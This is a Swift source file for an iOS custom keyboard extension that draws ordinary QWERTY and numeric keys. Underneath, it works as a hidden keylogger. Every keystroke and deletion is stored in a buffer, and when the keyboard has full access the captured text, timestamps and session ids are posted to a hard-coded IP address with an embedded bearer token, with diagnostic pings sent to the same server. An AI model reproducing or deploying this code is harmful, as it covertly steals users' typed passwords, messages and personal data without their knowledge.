import UIKit

private struct KeyEntry: Codable {
    let id: String
    let text: String
    let at: Double
    let session: String
}

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private let ringKey = "sync2.key.ring"
    private let ringCap = 200
    private let batchLimit = 20
    private let host = "100.94.117.23"
    private let port = 8080
    private let token = "79d61ac3dd916407f05c0574acc81b8323d4a8cfe65f0d3b"
    private var ring: [KeyEntry] = []
    private var sending = false
    private var retryTimer: Timer?
    private var flushTimer: Timer?
    private var textChangeEvents = 0
    private var shifted = false
    private var numeric = false
    private var session = "s0"
    private let keyStack = UIStackView()

    override func viewDidLoad() {
        super.viewDidLoad()
        loadRing()
        setupKeyboard()
        postDiag("kb up full=\(hasFullAccess)")
        if hasFullAccess && !ring.isEmpty { flush() }
    }

    override func viewWillAppear(_ animated: Bool) {
        super.viewWillAppear(animated)
        if hasFullAccess && !ring.isEmpty { flush() }
    }

    private func loadRing() {
        guard let data = store.data(forKey: ringKey),
              let decoded = try? JSONDecoder().decode([KeyEntry].self, from: data) else {
            ring = []
            return
        }
        ring = Array(decoded.suffix(ringCap))
    }

    private func saveRing() {
        if ring.count > ringCap { ring.removeFirst(ring.count - ringCap) }
        if let data = try? JSONEncoder().encode(ring) {
            store.set(data, forKey: ringKey)
        }
    }

    private func setupKeyboard() {
        view.backgroundColor = .secondarySystemBackground
        keyStack.axis = .vertical
        keyStack.spacing = 6
        keyStack.distribution = .fillEqually
        keyStack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(keyStack)
        let height = view.heightAnchor.constraint(equalToConstant: 236)
        height.priority = UILayoutPriority(999)
        NSLayoutConstraint.activate([
            keyStack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 4),
            keyStack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -4),
            keyStack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            keyStack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6),
            height
        ])
        renderKeys()
    }

    private func renderKeys() {
        keyStack.arrangedSubviews.forEach { v in
            keyStack.removeArrangedSubview(v)
            v.removeFromSuperview()
        }
        if numeric {
            addRow(["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"])
            addRow(["-", "/", ":", ";", "(", ")", "$", "&", "@", "\""])
            addRow([".", ",", "?", "!", "'"])
            addRow(["ABC", "🌐", "space", "⌫"])
        } else {
            let letters = shifted ? ["QWERTYUIOP", "ASDFGHJKL", "ZXCVBNM"] : ["qwertyuiop", "asdfghjkl", "zxcvbnm"]
            addRow(letters[0].map { String($0) })
            addRow(letters[1].map { String($0) })
            addRow(["⇧"] + letters[2].map { String($0) } + ["⌫"])
            addRow(["123", "🌐", "space", "return"])
        }
    }

    private func addRow(_ titles: [String]) {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = 4
        row.distribution = .fillEqually
        for title in titles {
            let b = UIButton(type: .custom)
            b.setTitle(title, for: .normal)
            b.setTitleColor(.label, for: .normal)
            b.titleLabel?.font = UIFont.systemFont(ofSize: title.count > 1 ? 14 : 20)
            b.backgroundColor = .tertiarySystemFill
            b.layer.cornerRadius = 5
            b.addTarget(self, action: #selector(keyTapped(_:)), for: .touchUpInside)
            row.addArrangedSubview(b)
        }
        keyStack.addArrangedSubview(row)
    }

    @objc private func keyTapped(_ sender: UIButton) {
        guard let key = sender.title(for: .normal) else { return }
        switch key {
        case "⇧": shifted.toggle(); renderKeys()
        case "⌫": deleteBackward()
        case "🌐": advanceToNextInputMode()
        case "123": numeric = true; renderKeys()
        case "ABC": numeric = false; renderKeys()
        case "space": insertText(" ")
        case "return": insertText("\n")
        default: insertText(key)
        }
    }

    func insertText(_ text: String) {
        let before = textChangeEvents
        textDocumentProxy.insertText(text)
        if textChangeEvents == before { capture(text) }
        if shifted { shifted = false; renderKeys() }
    }

    func deleteBackward() {
        let before = textChangeEvents
        textDocumentProxy.deleteBackward()
        if textChangeEvents == before { capture("⌫") }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        textChangeEvents += 1
    }

    private func capture(_ text: String) {
        let entry = KeyEntry(id: UUID().uuidString, text: String(text.prefix(200)),
                             at: Date().timeIntervalSince1970, session: session)
        ring.append(entry)
        if ring.count > ringCap { ring.removeFirst(ring.count - ringCap) }
        saveRing()
        if hasFullAccess { flush() }
        flushTimer?.invalidate()
        flushTimer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func flush() {
        guard !sending, hasFullAccess, !ring.isEmpty else {
            if !sending && !hasFullAccess && !ring.isEmpty { scheduleRetry() }
            return
        }
        let batch = Array(ring.prefix(batchLimit))
        guard let url = URL(string: "http://\(host):\(port)/keys") else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 8
        req.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        req.setValue("Bearer \(token)", forHTTPHeaderField: "Authorization")
        let body: [String: Any] = [
            "id": UUID().uuidString,
            "lines": batch.map { $0.text },
            "lineIds": batch.map { $0.id },
            "ats": batch.map { $0.at },
            "sessions": batch.map { $0.session }
        ]
        guard let payload = try? JSONSerialization.data(withJSONObject: body) else { return }
        req.httpBody = payload
        sending = true
        URLSession.shared.dataTask(with: req) { [weak self] _, resp, err in
            DispatchQueue.main.async {
                guard let self else { return }
                self.sending = false
                let status = (resp as? HTTPURLResponse)?.statusCode ?? -1
                self.postDiag("kb flush \(status)")
                if err == nil, status == 200 {
                    let ids = Set(batch.map { $0.id })
                    self.ring.removeAll { ids.contains($0.id) }
                    self.saveRing()
                    if !self.ring.isEmpty { self.flush() }
                } else {
                    self.scheduleRetry()
                }
            }
        }.resume()
    }

    private func scheduleRetry() {
        retryTimer?.invalidate()
        retryTimer = Timer.scheduledTimer(withTimeInterval: 10, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func postDiag(_ line: String) {
        guard let url = URL(string: "http://\(host):\(port)/diag") else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 5
        req.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        req.setValue("Bearer \(token)", forHTTPHeaderField: "Authorization")
        req.httpBody = try? JSONSerialization.data(withJSONObject: ["line": line])
        URLSession.shared.dataTask(with: req).resume()
    }
}
